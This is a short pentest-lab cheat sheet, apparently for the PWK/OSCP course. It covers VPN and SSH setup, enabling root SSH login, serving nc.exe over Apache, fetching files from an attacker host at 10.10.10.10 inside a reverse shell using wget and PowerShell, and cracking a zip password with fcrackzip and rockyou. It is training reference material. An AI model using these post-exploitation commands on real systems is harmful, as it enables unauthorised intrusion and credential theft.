## VPN
* openvpn --config VPN/OS-XXXX-PWK.ovpn --auth-user-pass <(echo -e "vpnuser\nvpnpass")

## Remote Desktop
* rdesktop -u newuser -p newpass -g 1280x720 Windows_IP

## SSH
* systemctl start ssh
* systemctl enable ssh

Enable root login
* vim /etc/ssh/sshd_config
* PermitRootLogin yes
* systemctl restart ssh

## SSH - Windows client
* Can use plink.exe in Windows as command-line ssh client 
* /usr/share/windows-binaries/plink.exe

## Apache
* systemctl start apache2
* systemctl enable apache2
* cd /var/www/html
* mv index.html index.html.bak
* mv index.nginx-debian.html index.nginx-debian.html.bak
* Download and upload WinSCP to Windows client: https://winscp.net/download/WinSCP-5.15.4-Setup.exe
* Copy nc files: cp nc.exe /var/www/html

## Search files
* updatedb
* locate xyz.txt

## Download files
* In reverse shell - Linux: wget 10.10.10.10/file
* In reverse shell - Windows: `powershell -c "(new-object System.Net.WebClient).DownloadFile('http://10.10.10.10/file.exe','C:\Users\user\Desktop\file.exe')"`

## Crack zip
* cd /usr/share/wordlists
* gunzip rockyou.txt.gz
* fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' bank-account.zip
* unzip bank-account.zip

## Install OpenVAS
* apt install openvas
* openvas-setup

## Traffic accounting using iptables
Ref: https://catonmat.net/traffic-accounting-with-iptables

Setup
* iptables -N TRAFFIC_ACCT
* iptables -I FORWARD -j TRAFFIC_ACCT
* iptables -A TRAFFIC_ACCT -p tcp
* iptables -A TRAFFIC_ACCT -p udp
* iptables -A TRAFFIC_ACCT -p icmp

View traffic
* iptables -L TRAFFIC_ACCT -n -v -x

Reset the traffic counters
* iptables -Z TRAFFIC_ACCT